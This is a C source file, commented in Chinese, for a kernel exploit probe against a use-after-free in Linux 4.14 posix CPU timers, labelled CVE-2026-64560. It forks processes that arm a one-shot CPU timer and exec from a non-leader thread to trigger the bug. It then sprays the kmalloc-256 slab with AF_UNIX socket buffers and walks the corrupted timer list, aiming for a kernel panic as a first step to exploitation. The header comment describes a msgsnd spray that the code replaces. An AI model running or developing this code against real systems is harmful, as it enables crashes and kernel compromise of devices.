/* cve_2026_64560_spray.c —— CVE-2026-64560 回收版探针 v1（目标：先拿到"panic 命中"）
 *
 * 前提（已在 docs/07 §10~§12 验证）：
 *   - 4.14 上这是**确定性 UAF**：de_thread() 先 release_task(old leader)（sighand=NULL），
 *     再 exit_itimers() ⇒ posix_cpu_timer_del() 走 sighand==NULL 分支 ⇒ 不 list_del、
 *     对象被释放，但节点仍挂在 sig->cpu_timers。
 *   - sizeof(struct k_itimer) = 240 ⇒ 与 kmalloc-256 合并（SLAB_MERGE_DEFAULT=y）。
 *
 * 本探针 v1：
 *   1) child：arm 一个**一次性**（interval=0）的 CLOCK_PROCESS_CPUTIME_ID 定时器，
 *      再让非 leader 线程 exec 自己 ⇒ 触发上面的 UAF；
 *   2) helper（exec 后的新映像）：用 msgsnd 喷 kmalloc-256（msgsz=200 ⇒ 0x30 头 + 200 = 248 ≤ 256），
 *      内容填 0x41…；然后 arm/delete CPU 定时器并烧 CPU，逼 run_posix_cpu_timers() 遍历被污染的链。
 *
 * 判读：panic/重启 = 命中（freed 节点被回收成垃圾数据后，遍历/摘链踩到）；
 *       跑完 done 且设备正常 = 这一轮没对上槽位（调 MSG_N / 重试）。
 *
 * 用法：ROUNDS=10 CHILDREN=4 MSG_N=512 ./cve_64560_spray
 */
#define _GNU_SOURCE
#include <errno.h>
#include <pthread.h>
#include <signal.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <time.h>
#include <unistd.h>
#include <sys/socket.h>
#include <sys/wait.h>

static char g_self[256];

static int env_on(const char *k, int d) { const char *v = getenv(k); return v ? atoi(v) : d; }

static void burn_cpu_ms(int ms) {
    struct timespec t0, t;
    clock_gettime(CLOCK_MONOTONIC, &t0);
    for (;;) {
        clock_gettime(CLOCK_MONOTONIC, &t);
        long el = (t.tv_sec - t0.tv_sec) * 1000 + (t.tv_nsec - t0.tv_nsec) / 1000000;
        if (el >= ms) break;
        __asm__ volatile("yield" ::: "memory");
    }
}

/* 喷 kmalloc-256：AF_UNIX dgram 的 skb 数据块（本机 msgsnd/add_key 都不可用） */
static int spray_skb(int n, int len) {
    int sv[2];
    if (socketpair(AF_UNIX, SOCK_DGRAM, 0, sv) != 0) {
        fprintf(stderr, "[spray] socketpair errno=%d\n", errno); return -1;
    }
    int snd = 1 << 20, rcv = 1 << 20;
    setsockopt(sv[0], SOL_SOCKET, SO_SNDBUF, &snd, sizeof(snd));
    setsockopt(sv[1], SOL_SOCKET, SO_RCVBUF, &rcv, sizeof(rcv));
    static char buf[1024];
    memset(buf, 0x41, sizeof(buf));
    if (len > (int)sizeof(buf)) len = sizeof(buf);
    int ok = 0;
    for (int i = 0; i < n; i++) {
        if (send(sv[0], buf, (size_t)len, MSG_DONTWAIT) == len) ok++;
    }
    fprintf(stderr, "[spray] skb ok=%d/%d len=%d\n", ok, n, len);
    return ok;
}

static int helper_main(void) {
    int n = env_on("MSG_N", 512);
    int len = env_on("SPRAY_LEN", 200);
    int got = spray_skb(n, len);

    struct sigevent sev;
    memset(&sev, 0, sizeof(sev));
    sev.sigev_notify = SIGEV_NONE;
    timer_t ts[16];
    for (int i = 0; i < 16; i++) {
        ts[i] = 0;
        if (timer_create(CLOCK_PROCESS_CPUTIME_ID, &sev, &ts[i]) == 0) {
            struct itimerspec its;
            memset(&its, 0, sizeof(its));
            its.it_value.tv_nsec = 1000;
            timer_settime(ts[i], 0, &its, NULL);
        }
    }
    burn_cpu_ms(300);
    for (int i = 0; i < 16; i++) if (ts[i]) timer_delete(ts[i]);
    fprintf(stderr, "[spray] helper done (sprayed=%d)\n", got);
    return 0;
}

struct exec_arg { int dummy; };

static void *exec_thread(void *arg) {
    (void)arg;
    char *argv[] = { g_self, (char *)"--helper", NULL };
    execve(g_self, argv, environ);
    int e = errno;
    fprintf(stderr, "[spray] execve failed errno=%d\n", e);
    _exit(111);
}

static int child_attempt(void) {
    struct sigevent sev;
    memset(&sev, 0, sizeof(sev));
    sev.sigev_notify = SIGEV_NONE;

    timer_t t = 0;
    if (timer_create(CLOCK_PROCESS_CPUTIME_ID, &sev, &t) != 0) {
        fprintf(stderr, "[spray] child timer_create errno=%d\n", errno);
        _exit(112);
    }
    struct itimerspec its;
    memset(&its, 0, sizeof(its));
    its.it_value.tv_nsec = 1000;          /* 一次性：interval 保持 0 */
    timer_settime(t, 0, &its, NULL);

    pthread_t th;
    if (pthread_create(&th, NULL, exec_thread, NULL) != 0) _exit(113);
    for (;;) pause();
}

int main(int argc, char **argv) {
    if (argc > 1 && strcmp(argv[1], "--helper") == 0) return helper_main();

    ssize_t n = readlink("/proc/self/exe", g_self, sizeof(g_self) - 1);
    if (n <= 0) snprintf(g_self, sizeof(g_self), "%s", "/data/local/tmp/cve_64560_spray");
    else g_self[n] = 0;

    int rounds   = env_on("ROUNDS", 10);
    int children = env_on("CHILDREN", 4);
    fprintf(stderr, "[spray] self=%s rounds=%d children=%d msg_n=%d\n",
            g_self, rounds, children, env_on("MSG_N", 512));

    for (int r = 0; r < rounds; r++) {
        pid_t pids[64];
        if (children > 64) children = 64;
        for (int c = 0; c < children; c++) {
            pid_t pid = fork();
            if (pid == 0) child_attempt();
            pids[c] = pid;
        }
        for (int c = 0; c < children; c++) if (pids[c] > 0) waitpid(pids[c], NULL, 0);
        if ((r % 5) == 0) fprintf(stderr, "[spray] round %d/%d alive\n", r, rounds);
    }
    fprintf(stderr, "[spray] done, no observable crash\n");
    return 0;
}
